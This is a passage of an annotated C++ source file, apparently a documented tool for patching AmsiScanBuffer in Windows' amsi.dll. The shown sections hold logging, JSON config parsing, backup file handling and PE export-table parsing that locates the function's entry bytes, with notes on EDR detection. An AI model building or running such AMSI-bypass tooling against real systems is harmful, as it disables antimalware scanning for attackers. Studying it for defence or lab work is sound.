        else if (c < 0x20 || (!ok && c >= 0x80)) {  // C0 控制字符或非法 UTF-8 高字节统一转 \u00XX
            char b[8]; std::snprintf(b, sizeof(b), "\\u%04X", static_cast<unsigned>(c)); out += b;
        } else out.push_back(static_cast<char>(c));  // 合法可打印字节与 UTF-8 多字节原样保留
    }
    return out;
}
// one_line：把换行/回车替换为空格并按 max_bytes 截断，保证 D02 日志字段为单行且长度受控。
std::string one_line(const std::string& s, size_t max_bytes) {
    std::string t;
    for (char ch : s) {
        t.push_back((ch == '\r' || ch == '\n') ? ' ' : ch);
        if (t.size() >= max_bytes) break;  // 达到上限立即停止，避免日志过长
    }
    return t;
}
// level_value / log_level_valid：级别名到 0..3 数值的映射与枚举合法性判断。
// level_value 假定输入已合法（非法名会归到 3=ERROR），配置阶段须先用 log_level_valid 校验。
int level_value(const std::string& s) {
    if (s == "DEBUG") return 0;
    if (s == "INFO") return 1;
    if (s == "WARN") return 2;
    return 3;  // ERROR
}
bool log_level_valid(const std::string& s) {
    return s == "DEBUG" || s == "INFO" || s == "WARN" || s == "ERROR";
}
// emit_log：向 stderr 输出一行 D02 JSON Lines 记录。输入 level/event/rc/msg 及可选 err（非空才写）、
// bytes（非负才写）；无返回值。级别低于 g_log_level 时直接丢弃，写失败不改变程序退出码。
void emit_log(const char* level, const std::string& event, int rc, const std::string& msg,
              const std::string& err = std::string(), int bytes = -1) {
    if (level_value(level) < g_log_level) return;  // 低于当前日志级别的事件不写
    // D02 固定字段每行必出；可选字段不适用时省略，不写 null。
    std::string line = "{\"ts\":\"" + utc_now_ms() + "\",\"level\":\"" + level +
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + json_escape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(one_line(msg, kMaxMsgBytes)) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(one_line(err, 400)) + "\"";  // err 上限 400 字节
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);  // -1 表示本事件不带字节数
    line += "}";
    if (line.size() > 4096) line = one_line(line, 4093) + "...}";  // D02 单条 ≤4 KiB
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fputc('\n', stderr);  // 一行一条 JSON 对象
    std::fflush(stderr);  // 立即刷新，stderr 被重定向时实时落盘
}
```
条件：见卡头前提；本段另需 `stderr` 可写（重定向到文件时由调用方把文件放在仅当前用户可读写的隔离目录，测试后删除）。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 含模块地址、RVA、基线与写入字节数，属本机操作留痕，不含凭据与测试内容。

### 4. UTF-8 路径转换与 JsonReader 基础工具

本段提供 Win32 宽字符路径转换、ASCII 不区分大小写比较，以及 `JsonReader` 的类声明、顶层对象解析与词法基础工具。`parse_top` 只接受扁平顶层对象，拒绝重复键并按 `known` 集合收集白名单字段，未知字段只累加计数而不记录字段名与值；语法错误时把首个原因写入 `err` 并返回 `false`，由 `load_json_config` 归 `E_JSON`（退出 3）。

```cpp
// AmsiScanBuffer补丁.cpp 第 4/11 段：UTF-8 路径转换与 JsonReader 基础工具
// AmsiScanBuffer补丁.cpp 第 4/11 段：UTF-8 路径转换与 JsonReader 基础工具
// ---------------- UTF-8 路径与最小 JSON 解析器 ----------------
// utf8_to_wide：用 Win32 MultiByteToWideChar 严格校验 UTF-8 并转换为 UTF-16 路径。
// 输入字节串 s 与输出 out；先以 nullptr 缓冲探测所需 wchar_t 数，再写入 out。
// 空串、含非法 UTF-8 或转换失败返回 false（调用方归 E_ARG）；成功返回 true。
bool utf8_to_wide(const std::string& s, std::wstring& out) {
    if (s.empty()) return false;  // 空路径非法
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;  // MB_ERR_INVALID_CHARS 使非法序列在此被拒绝
    out.resize(static_cast<size_t>(n));
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), &out[0], n);
    return true;
}
// equals_ignore_ascii_case：仅对 ASCII A-Z 做大小写折叠的等长宽字符串比较。
// 用于核对 GetModuleFileNameW 得到的加载路径是否等于 System32\amsi.dll；非 ASCII 字符按原码点比较。
bool equals_ignore_ascii_case(const std::wstring& a, const std::wstring& b) {
    if (a.size() != b.size()) return false;  // 长度不同直接不等
    for (size_t i = 0; i < a.size(); ++i) {
        wchar_t x = a[i], y = b[i];
        if (x >= L'A' && x <= L'Z') x = static_cast<wchar_t>(x + (L'a' - L'A'));  // 仅折叠 ASCII 大写
        if (y >= L'A' && y <= L'Z') y = static_cast<wchar_t>(y + (L'a' - L'A'));
        if (x != y) return false;  // 任一位不等即提前返回
    }
    return true;
}
// 仅解析扁平顶层对象：语法合法、拒绝重复键、收集 known 字段、未知字段只计数。
// JsonReader：单遍递归下降的 RFC 8259 子集解析器，只依赖标准库；
// 构造时保存配置文本引用，parse_top 填充字段表与未知字段计数，限制嵌套深度 ≤kMaxJsonDepth。
class JsonReader {
public:
    JsonReader(const std::string& s) : s_(s) {}  // 仅保存引用，调用期间 s 必须保持有效
    // parse_top：解析顶层 JSON 对象。输入 out（白名单字段表）、known（允许收集的键）、
    // unknown（未知键计数）与 err（首个语法错误原因）；返回 true 表示对象语法合法且无重复键。
    // 失败分支由 load_json_config 统一归 E_JSON（退出 3）。
    bool parse_top(std::map<std::string, std::string>& out, const std::set<std::string>& known,
                   size_t& unknown, std::string& err) {
        err_ = &err; ws();  // 绑定错误输出缓冲并跳过对象前空白
        if (!eat('{')) return fail("top-level value is not an object");  // 顶层必须为对象
        ws(); if (eat('}')) return true;  // 空对象 {} 直接合法
        while (true) {
            ws(); std::string key;
            if (!parse_string(key)) return false;  // 键必须是合法 JSON 字符串
            if (out.count(key)) return fail("duplicate key in object");  // 重复键一律拒绝
            ws(); if (!eat(':')) return fail("expected ':' after key");  // 键后必须为冒号
            ws(); std::string val;
            if (!parse_value(val)) return false;  // 解析并校验字段值
            if (known.count(key)) out[key] = val; else ++unknown;  // 未知字段只计数，不打印名字与值
            ws(); if (eat(',')) continue;  // 逗号后继续读下一个键
            if (eat('}')) return true;  // 右花括号结束对象
            return fail("expected ',' or '}' in object");  // 非逗号也非右花括号即语法错误
        }
    }
private:
    const std::string& s_; size_t pos_ = 0; int depth_ = 0; std::string* err_ = nullptr;  // 输入引用、当前位置、嵌套深度与错误缓冲
    // fail：仅在 err 为空时记录首个错误原因，返回 false 便于直接 return。
    bool fail(const char* m) { if (err_->empty()) *err_ = m; return false; }
    // ws：跳过 RFC 8259 允许的四种空白字符，不修改其他位置。
    void ws() { while (pos_ < s_.size() && (s_[pos_] == ' ' || s_[pos_] == '\t' || s_[pos_] == '\r' || s_[pos_] == '\n')) ++pos_; }
    // eat：当前字符匹配 c 则前移一位并返回 true，否则保持位置不变返回 false。
    bool eat(char c) { if (pos_ < s_.size() && s_[pos_] == c) { ++pos_; return true; } return false; }
    // hex4：读取 \u 转义后的 4 位十六进制码元到 v；剩余不足或含非十六进制字符返回 false。
    bool hex4(unsigned& v) {
        if (pos_ + 4 > s_.size()) return fail("truncated \\u escape");
        v = 0;
        for (int i = 0; i < 4; ++i) { int d = hex_val(s_[pos_++]); if (d < 0) return fail("invalid hex digit"); v = (v << 4) | static_cast<unsigned>(d); }
        return true;
    }
    // append_utf8：把码点按 1/2/3/4 字节 UTF-8 模板追加到 o；调用方保证码点合法且不在代理区。
    static void append_utf8(std::string& o, uint32_t cp) {
        if (cp < 0x80) o.push_back(static_cast<char>(cp));
        else if (cp < 0x800) { o += static_cast<char>(0xC0 | (cp >> 6)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
        else if (cp < 0x10000) { o += static_cast<char>(0xE0 | (cp >> 12)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
        else { o += static_cast<char>(0xF0 | (cp >> 18)); o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
    }
```
条件：见卡头前提；本段另需输入文本已由 `load_json_config` 限制在 1 MiB 内且为无 BOM 的合法 UTF-8。
检测/噪声：无独立行为，随主流程（配置合并与命令行解析 resolve_options）触发；纯内存解析不产生文件或进程事件。

### 5. JsonReader 字符串与值解析

本段补齐 `JsonReader` 的 `parse_string` 与 `parse_value`：前者解码转义序列（含 `\uD800..\uDBFF` 与 `\uDC00..\uDFFF` 代理对合并为补充平面码点）并拒绝未转义控制字符与孤立代理项；后者把字符串写入输出参数，非字符串（对象/数组/布尔/null/数字）只做语法校验并写入单字节标记 `\\x01`，供 `load_json_config` 检出字段类型不符（`E_VERIFY`）。嵌套深度超过 `kMaxJsonDepth` 即失败。

```cpp
// AmsiScanBuffer补丁.cpp 第 5/11 段：JsonReader 字符串与值解析
// AmsiScanBuffer补丁.cpp 第 5/11 段：JsonReader 字符串与值解析
    // parse_string：解析双引号包围的 JSON 字符串并解码转义，结果写入 out。
    // 返回 true 表示遇到闭合引号；未闭合、未转义控制字符、非法转义或孤立代理项返回 false。
    bool parse_string(std::string& out) {
        if (!eat('"')) return fail("expected string");  // 起始必须是双引号
        out.clear();
        static const char kEscChars[] = "\"\\/bfnrt";
        static const char kEscVals[] = {'"', '\\', '/', '\b', '\f', '\n', '\r', '\t'};  // 与 kEscChars 一一对应
        while (pos_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[pos_++]);  // 逐字节扫描
            if (c == '"') return true;  // 未转义双引号结束字符串
            if (c < 0x20) return fail("unescaped control character");  // 控制字符必须转义
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }  // 普通字节（含 UTF-8 多字节）原样写入
            if (pos_ >= s_.size()) return fail("unterminated escape");  // 反斜杠后缺字符
            char e = s_[pos_++];
            const char* esc = std::strchr(kEscChars, e);  // 查表处理简单单字符转义
            if (esc && *esc) out.push_back(kEscVals[esc - kEscChars]);
            else if (e == 'u') {
                unsigned hi = 0; if (!hex4(hi)) return false;  // 读取 4 位十六进制高代理或码元
                uint32_t cp = hi;
                if (hi >= 0xD800u && hi <= 0xDBFFu) {  // 高代理必须紧跟 \uDC00..\uDFFF 低代理
                    if (pos_ + 1 >= s_.size() || s_[pos_] != '\\' || s_[pos_ + 1] != 'u') return fail("lone high surrogate");
                    pos_ += 2; unsigned lo = 0; if (!hex4(lo)) return false;
                    if (lo < 0xDC00u || lo > 0xDFFFu) return fail("invalid low surrogate");
                    cp = 0x10000u + ((hi - 0xD800u) << 10) + (lo - 0xDC00u);  // 代理对合并为补充平面码点
                } else if (hi >= 0xDC00u && hi <= 0xDFFFu) return fail("lone low surrogate");  // 拒绝孤立低代理
                append_utf8(out, cp);  // 编码回 UTF-8 追加
            } else return fail("invalid escape sequence");  // 未知转义字符非法
        }
        return fail("unterminated string");  // 文本耗尽仍未闭合引号
    }
    // parse_value：解析并校验一个 JSON 值。字符串写入 out；非字符串写入单字节标记 \x01 供类型校验。
    // 对象/数组只做语法跳过并受 kMaxJsonDepth 深度限制；布尔/null/数字仅做词法校验。
    // 返回 true 表示语法合法，false 表示值非法（parse_top 随之失败并由 load_json_config 归 E_JSON）。
    bool parse_value(std::string& out) {  // 字符串写入 out，非字符串写入单字节标记 \x01 供类型校验
        if (pos_ >= s_.size()) return fail("unexpected end of input");
        char c = s_[pos_];
        out.assign(1, '\1');  // 先置非字符串标记，parse_string 成功时会覆盖它
        if (c == '"') return parse_string(out);
        if (c == '{' || c == '[') {
            if (++depth_ > kMaxJsonDepth) return fail("JSON nesting too deep");  // 防止深嵌套耗尽栈
            char close = c == '{' ? '}' : ']';  // 对象与数组使用各自的闭合符
            ++pos_; ws(); bool ok = true;
            if (!eat(close)) while (true) {
                if (c == '{') { std::string k; if (!parse_string(k)) { ok = false; break; } ws(); if (!eat(':')) { ok = false; break; } ws(); }  // 对象元素需「键:值」
                std::string dummy;
                if (!parse_value(dummy)) { ok = false; break; }  // 递归校验嵌套值（丢弃其文本）
                ws(); if (eat(',')) { ws(); continue; }  // 逗号后继续下一个元素
                ok = eat(close); break;  // 否则必须是闭合符
            }
            --depth_;  // 无论成功失败都恢复深度计数
            return ok ? true : fail("expected ',' or closing bracket");
        }
        if (s_.compare(pos_, 4, "true") == 0) { pos_ += 4; return true; }  // true 字面量
        if (s_.compare(pos_, 5, "false") == 0) { pos_ += 5; return true; }  // false 字面量
        if (s_.compare(pos_, 4, "null") == 0) { pos_ += 4; return true; }  // null 字面量
        if (pos_ < s_.size() && s_[pos_] == '-') ++pos_;  // 可选负号
        if (pos_ >= s_.size()) return fail("truncated number");
        if (s_[pos_] == '0') ++pos_;  // 前导 0 只能单独成整数部分
        else if (s_[pos_] >= '1' && s_[pos_] <= '9') while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;  // 非零开头后跟数字
        else return fail("invalid number");
        for (int part = 0; part < 2; ++part) {  // 依次处理可选小数部分与指数部分
            char mark = part == 0 ? '.' : (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E') ? s_[pos_] : 0);
            if (!mark) continue;
            ++pos_;  // 跳过小数点或 e/E
            if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;  // 指数可选正负号
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return fail("invalid fraction/exponent");  // 标记后必须有数字
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;  // 跳过数字串
        }
        return true;
    }
};
```
条件：见卡头前提；本段为纯内存解析，输入文本已由 `load_json_config` 限制在 1 MiB 内且为无 BOM 的合法 UTF-8。
检测/噪声：无独立行为，随主流程（配置合并与命令行解析 resolve_options）触发；不产生文件或进程事件。

### 6. 有限长文件读写与备份原字节读取

本段提供受大小上限约束的文件读写与备份解析：`read_file_limited` 分块读入并将缺失、拒绝访问、路径非法、超限与 I/O 错误区分到 `FileResult`，`write_text_file` 循环写满并调用 `FlushFileBuffers` 落盘；`read_backup_orig` 从备份文本中定位 `orig_hex=` 行并解析出原 6 字节，供 `--restore` 恢复与 `--backup` 复用。备份文件格式非法返回 `BackupResult::BadFormat`（退出 3）。

```cpp
// AmsiScanBuffer补丁.cpp 第 6/11 段：有限长文件读写与备份原字节读取
// AmsiScanBuffer补丁.cpp 第 6/11 段：有限长文件读写与备份原字节读取
// ---------------- 文件读取与备份 ----------------
// FileResult：文件读取的分类结果，供调用方映射到 D02 退出码 1/3/4 与错误短码。
enum class FileResult { Ok, NotFound, AccessDenied, InvalidPath, TooLarge, IoError };
// read_file_limited：以 GENERIC_READ 打开并分块读入不超过 max_bytes 的文件内容。
// 输入宽字符路径、上限、输出 out 与 Win32 错误码 winerr；返回 FileResult 分类。
// 句柄由局部 Closer 析构关闭；读失败或提前 EOF 时清空 out 防止使用不完整数据。
FileResult read_file_limited(const std::wstring& path, size_t max_bytes, std::vector<uint8_t>& out, DWORD& winerr) {
    out.clear(); winerr = 0;
    if (path.empty() || path.size() > kMaxPathChars) { winerr = ERROR_INVALID_PARAMETER; return FileResult::InvalidPath; }  // 空串或超 260 字符
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        winerr = GetLastError();  // 立即保存，后续 API 会覆盖 GetLastError
        if (winerr == ERROR_FILE_NOT_FOUND || winerr == ERROR_PATH_NOT_FOUND) return FileResult::NotFound;
        if (winerr == ERROR_ACCESS_DENIED) return FileResult::AccessDenied;  // 归 E_PERM(4)
        return FileResult::IoError;
    }
    struct Closer { HANDLE h; ~Closer() { if (h != INVALID_HANDLE_VALUE) CloseHandle(h); } } closer{h};  // 异常与提前返回均关闭句柄
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0) { winerr = GetLastError(); return FileResult::IoError; }  // 查询大小失败
    if (static_cast<uint64_t>(sz.QuadPart) > max_bytes) return FileResult::TooLarge;  // 超限拒绝，不分配大缓冲
    out.resize(static_cast<size_t>(sz.QuadPart));  // 按文件大小一次分配
    size_t done = 0;
    while (done < out.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(out.size() - done, 1u << 20)), got = 0;  // 每次最多读 1 MiB
        if (!ReadFile(h, out.data() + done, want, &got, nullptr)) { winerr = GetLastError(); out.clear(); return FileResult::IoError; }
        if (got == 0) { winerr = ERROR_HANDLE_EOF; out.clear(); return FileResult::IoError; }  // 短读/提前 EOF 视为 I/O 错误
        done += got;
    }
    return FileResult::Ok;
}
// write_text_file：以 CREATE_ALWAYS 覆盖写入备份文本并 FlushFileBuffers 确保落盘。
// 输入路径与文本、输出 winerr；写入失败或刷新失败返回 false（调用方按错误码归 4/E_PERM 或 2/E_INTERNAL）。
bool write_text_file(const std::wstring& path, const std::string& text, DWORD& winerr) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);  // 独占写，覆盖旧备份
    if (h == INVALID_HANDLE_VALUE) { winerr = GetLastError(); return false; }
    struct Closer { HANDLE h; ~Closer() { CloseHandle(h); } } closer{h};  // 作用域结束关闭句柄
    size_t done = 0;
    while (done < text.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(text.size() - done, 1u << 20)), wrote = 0;  // 每次最多写 1 MiB
        if (!WriteFile(h, text.data() + done, want, &wrote, nullptr) || wrote == 0) { winerr = GetLastError(); return false; }  // 写失败或零写均失败
        done += wrote;
    }
    if (!FlushFileBuffers(h)) { winerr = GetLastError(); return false; }  // 落盘失败同样判为备份失败
    return true;
}
// BackupResult：读取备份原字节的分类结果，区分缺失/拒绝访问/格式非法/IO 错误。
enum class BackupResult { Ok, NotFound, AccessDenied, BadFormat, IoError };
// read_backup_orig：从备份文本中查找 "orig_hex=" 行并解析出 kPatchLen 个原始字节。
// 输入路径、输出字节数组 out 与 winerr；返回 BackupResult。格式非法或缺少该行返回 BadFormat，
// 文件不存在/路径非法统一返回 NotFound（便于 --restore 回退到磁盘导出字节）。
BackupResult read_backup_orig(const std::wstring& path, std::array<uint8_t, kPatchLen>& out, DWORD& winerr) {
    std::vector<uint8_t> data;
    FileResult fr = read_file_limited(path, kMaxBackupBytes, data, winerr);  // 备份文本上限 8 KiB
    if (fr == FileResult::NotFound || fr == FileResult::InvalidPath) return BackupResult::NotFound;
    if (fr == FileResult::AccessDenied) return BackupResult::AccessDenied;
    if (fr != FileResult::Ok || data.empty()) return BackupResult::IoError;  // 超限或读失败
    std::string text(reinterpret_cast<const char*>(data.data()), data.size());
    if (!is_valid_utf8(text)) return BackupResult::BadFormat;  // 备份文本须为合法 UTF-8
    size_t pos = 0;
    while (pos < text.size()) {
        size_t eol = text.find('\n', pos);  // 逐行扫描，兼容 LF 与 CRLF
        std::string line = text.substr(pos, eol == std::string::npos ? eol : eol - pos);
        if (!line.empty() && line.back() == '\r') line.pop_back();  // 去掉 CRLF 的行尾回车
        if (line.compare(0, 9, "orig_hex=") == 0)  // 行首匹配 9 字节键名
            return parse_hex_bytes(line.substr(9), out.data(), kPatchLen) ? BackupResult::Ok : BackupResult::BadFormat;
        if (eol == std::string::npos) break;  // 最后一行无换行符
        pos = eol + 1;
    }
    return BackupResult::BadFormat;  // 文件存在但没有合法的 orig_hex 行
}
```
条件：见卡头前提；本段另需备份路径与配置路径已通过 UTF-8 与 260 字符校验，且目标目录对当前用户可写。
检测/噪声：备份文件的创建/覆盖写入与读取属于本地文件访问，可被文件审计或 EDR 文件遥测记录；`--selftest` 路径不触发本段。

### 7. 磁盘 PE32+ 导出表入口字节解析

本段提供小端读取辅助 `rd16`/`rd32` 与 `disk_export_bytes`：只读解析 System32 下 `amsi.dll` 的 DOS/NT 头、PE32+ 可选头与导出目录，按导出名查出 `AmsiScanBuffer` 的 RVA 与入口前 6 字节。结果既用于 `--restore` 无备份时的恢复源兜底，也与内存入口对比输出 `disk.orig` 告警；任何结构越界或导出缺失都返回 `false` 并记录原因，由调用方降级为 WARN 或退出 3。

```cpp
// AmsiScanBuffer补丁.cpp 第 7/11 段：磁盘 PE32+ 导出表入口字节解析
// AmsiScanBuffer补丁.cpp 第 7/11 段：磁盘 PE32+ 导出表入口字节解析
// ---------------- 磁盘 PE32+ 导出表定位（供 --restore 兜底与差异比对） ----------------
// rd16 / rd32：从字节缓冲偏移 o 按小端读取 16/32 位无符号整数；调用方已校验 o+2/o+4 在范围内。
uint16_t rd16(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint16_t>(b[o] | (static_cast<unsigned>(b[o + 1]) << 8)); }
uint32_t rd32(const std::vector<uint8_t>& b, size_t o) {
    return static_cast<uint32_t>(b[o]) | (static_cast<uint32_t>(b[o + 1]) << 8) | (static_cast<uint32_t>(b[o + 2]) << 16) | (static_cast<uint32_t>(b[o + 3]) << 24);
}
// disk_export_bytes：从磁盘 PE32+ 文件的导出表读取指定导出函数入口前 kPatchLen 字节。
// 输入 path（System32\amsi.dll）、name（导出名）、输出 out（入口字节）与 out_rva、err（原因）；
// 返回 true 表示定位成功；文件不可读、非 PE32+、导出表越界或导出名不存在返回 false。
bool disk_export_bytes(const std::wstring& path, const char* name,
                       std::array<uint8_t, kPatchLen>& out, uint32_t& out_rva, std::string& err) {
    std::vector<uint8_t> b; DWORD winerr = 0;
    if (read_file_limited(path, kMaxDllBytes, b, winerr) != FileResult::Ok) { err = err_win("E_VERIFY", "cannot read disk amsi.dll", winerr); return false; }  // 上限 64 MiB
    if (b.size() < 0x40 || b[0] != 'M' || b[1] != 'Z') { err = "no MZ header"; return false; }  // DOS 头至少 0x40 字节且为 MZ
    uint32_t pe = rd32(b, 0x3C);  // DOS 头 +0x3C 的 e_lfanew
    if (static_cast<size_t>(pe) + 24 > b.size() || b[pe] != 'P' || b[pe + 1] != 'E') { err = "bad PE header"; return false; }  // PE 签名及 COFF 头范围
    size_t coff = static_cast<size_t>(pe) + 4, opt = coff + 20;  // COFF 头起点与可选头起点
    uint16_t nsec = rd16(b, coff + 2), optsz = rd16(b, coff + 16);  // 节数量与可选头大小
    // PE32+ 可选头偏移 112/116 为导出目录 RVA/Size；本卡只服务 x64。
    if (optsz < 120 || opt + optsz > b.size() || rd16(b, opt) != 0x20B) { err = "not PE32+"; return false; }  // Magic 必须为 0x20B
    uint32_t exp_rva = rd32(b, opt + 112), exp_size = rd32(b, opt + 116);  // DataDirectory[0] 导出目录
    if (exp_rva == 0 || exp_size < 40) { err = "no export directory"; return false; }  // 至少容纳 40 字节 IMAGE_EXPORT_DIRECTORY
    size_t sect = opt + optsz;  // 节表紧随可选头
    if (sect + static_cast<size_t>(nsec) * 40 > b.size()) { err = "bad section table"; return false; }  // 每节 40 字节不得越出文件
    // RVA → 文件偏移：逐节检查虚拟跨度与原始文件字节是否足够。
    auto rva_to_off = [&](uint32_t rva, size_t need, size_t& off) -> bool {
        for (uint16_t i = 0; i < nsec; ++i) {
            size_t s = sect + static_cast<size_t>(i) * 40;  // 第 i 个 IMAGE_SECTION_HEADER 起点
            uint32_t vs = rd32(b, s + 8), va = rd32(b, s + 12), rs = rd32(b, s + 16), rp = rd32(b, s + 20);  // VirtualSize/RVA/SizeOfRawData/PointerToRawData
            uint64_t delta = rva >= va ? static_cast<uint64_t>(rva) - va : 0xFFFFFFFFFFFFFFFFull;  // 节内偏移，越界用哨兵值
            uint64_t fo = static_cast<uint64_t>(rp) + delta;  // 对应文件偏移
            if (rva >= va && delta + need <= std::max<uint64_t>(vs, rs) && delta + need <= rs && fo + need <= b.size()) {
                off = static_cast<size_t>(fo); return true;  // 虚拟跨度、原始数据与文件尾都足够
            }
        }
        return false;  // 无节覆盖该 RVA 区间
    };
    size_t eo = 0;
    if (!rva_to_off(exp_rva, 40, eo)) { err = "export directory not mapped"; return false; }  // 导出目录必须落在原始数据内
    // IMAGE_EXPORT_DIRECTORY: +24 NumberOfNames, +28 AddressOfFunctions, +32 AddressOfNames, +36 AddressOfNameOrdinals
    uint32_t nn = rd32(b, eo + 24), frva = rd32(b, eo + 28), nrva = rd32(b, eo + 32), orva = rd32(b, eo + 36);
    if (nn == 0 || nn > 65536) { err = "bad export count"; return false; }  // 导出名数量上限防止长循环
    for (uint32_t i = 0; i < nn; ++i) {
        uint64_t nr = static_cast<uint64_t>(nrva) + static_cast<uint64_t>(i) * 4;  // 第 i 个导出名指针的 RVA
        if (nr > 0xFFFFFFFFull) break;  // 32 位 RVA 溢出时停止
        size_t po = 0, so = 0;
        if (!rva_to_off(static_cast<uint32_t>(nr), 4, po) || !rva_to_off(rd32(b, po), 1, so)) continue;  // 名称指针表或名称字符串不可映射则跳过
        size_t end = so;
        while (end < b.size() && b[end] != 0 && end - so < 256) ++end;  // 限定名称长度 ≤255
        if (end >= b.size() || std::strcmp(reinterpret_cast<const char*>(b.data() + so), name) != 0) continue;  // 按导出名精确匹配
        uint64_t oe = static_cast<uint64_t>(orva) + static_cast<uint64_t>(i) * 2;  // 序号表中第 i 项
        uint64_t fs = static_cast<uint64_t>(frva) + static_cast<uint64_t>(rd16(b, po)) * 4;  // 以序号索引函数地址表
        if (oe > 0xFFFFFFFFull || !rva_to_off(static_cast<uint32_t>(oe), 2, po)) { err = "ordinal table not mapped"; return false; }
        if (fs > 0xFFFFFFFFull || !rva_to_off(static_cast<uint32_t>(fs), 4, po)) { err = "function table not mapped"; return false; }
        uint32_t func_rva = rd32(b, po); size_t co = 0;  // 读出导出函数 RVA
        if (!rva_to_off(func_rva, kPatchLen, co)) { err = "export code not mapped"; return false; }  // 入口 6 字节必须在原始数据内
        std::copy(b.begin() + co, b.begin() + co + kPatchLen, out.begin());  // 拷贝磁盘原字节作为恢复依据
        out_rva = func_rva; return true;
    }
    err = "export not found"; return false;  // 遍历完成未命中目标导出名
}
```
条件：见卡头前提；本段另需 System32 下的 `amsi.dll` 可读且为 PE32+ 映像，导出表与函数入口落在原始数据内。
检测/噪声：读取磁盘 System32 `amsi.dll` 属于本地文件访问，可被文件审计或 EDR 文件读取遥测记录；不修改磁盘文件。

### 8. 运行选项与 JSON 配置文件加载

本段定义 `Options` 并实现 `load_json_config`：把配置文件路径转宽字符后按 1 MiB 上限读取，拒绝 BOM、非法 UTF-8、语法错误与重复键，并校验 `log_level` 字段类型为字符串。默认路径不存在时返回 0 跳过文件层；显式 `--config`/`CSKF_CONFIG` 不存在退出 1，拒绝访问退出 4（`E_PERM`），编码/语法/类型错误退出 3。

```cpp
// AmsiScanBuffer补丁.cpp 第 8/11 段：运行选项与 JSON 配置文件加载
// AmsiScanBuffer补丁.cpp 第 8/11 段：运行选项与 JSON 配置文件加载
// ---------------- 配置合并与命令行（D02 第 3 节） ----------------
// Options：resolve_options 合并后的运行选项；布尔开关对应 --help/--selftest/--restore/--probe，
// log_level 为最终日志级别，backup 为备份文本路径（UTF-8）。
struct Options {
    bool help = false, selftest = false, restore = false, probe = false;
    std::string log_level, backup;
};
// load_json_config：读取并解析 JSON 配置文件，输出 json_level（log_level 字段）与 unknown（未知字段计数）。
// 输入 path 与 explicit_path（是否由 --config/CSKF_CONFIG 显式指定）；返回 0 成功（含默认文件不存在）、
// 1=E_ARG（路径非法/显式文件缺失）、3=E_JSON/E_VERIFY（编码、语法或字段类型错误）、4=E_PERM（拒绝访问）。
int load_json_config(const std::string& path, bool explicit_path, std::string& json_level, size_t& unknown) {
    std::wstring wp; std::vector<uint8_t> data; DWORD winerr = 0;
    if (!utf8_to_wide(path, wp)) { emit_log("ERROR", "config.load", 1, "config path invalid UTF-8", err_code("E_ARG", "config path")); return 1; }  // 路径编码非法
    FileResult fr = read_file_limited(wp, kMaxConfigBytes, data, winerr);  // 按 D02 上限 1 MiB 读取
    if (fr == FileResult::NotFound) {
        if (explicit_path) { emit_log("ERROR", "config.load", 1, "explicit config file not found", err_code("E_ARG", "config file not found")); return 1; }  // 显式路径必须存在
        return 0;  // 默认路径不存在时跳过文件层
    }
    if (fr == FileResult::AccessDenied) { emit_log("ERROR", "config.load", 4, "config file not readable", err_win("E_PERM", "config access denied", winerr)); return 4; }  // 默认文件读取被拒同样退出 4
    if (fr == FileResult::InvalidPath) { emit_log("ERROR", "config.load", 1, "config path exceeds 260 chars", err_code("E_ARG", "config path")); return 1; }
    if (fr != FileResult::Ok || data.empty()) { emit_log("ERROR", "config.load", 3, "config empty or unreadable", err_code("E_JSON", "empty JSON document")); return 3; }  // 空文件或超限/IO 错误
    std::string text(reinterpret_cast<const char*>(data.data()), data.size());  // 二进制缓冲转字符串供编码与 JSON 校验
    bool bad = (data.size() >= 3 && data[0] == 0xEF && data[1] == 0xBB && data[2] == 0xBF) || !is_valid_utf8(text);  // 拒绝 UTF-8 BOM 与非法序列
    if (bad) { emit_log("ERROR", "config.load", 3, "config has BOM or invalid UTF-8", err_code("E_JSON", "invalid encoding")); return 3; }
    std::map<std::string, std::string> fields; std::string perr;  // 白名单字段表与首个语法错误原因
    if (!JsonReader(text).parse_top(fields, {"log_level"}, unknown, perr)) {  // 只收集 log_level；未知键仅计数
        emit_log("ERROR", "config.load", 3, "config JSON rejected: " + perr, err_code("E_JSON", perr)); return 3;
    }
    // 仅当 JSON 显式给出 log_level 时才回填 json_level；类型不符必须拒绝而非静默忽略。
    auto it = fields.find("log_level");
    if (it != fields.end()) {
        // parse_value 把非字符串值统一写成单字节 \x01 标记，据此识别字段类型错误。
        if (it->second.size() == 1 && it->second[0] == '\1') {  // parse_value 的非字符串标记
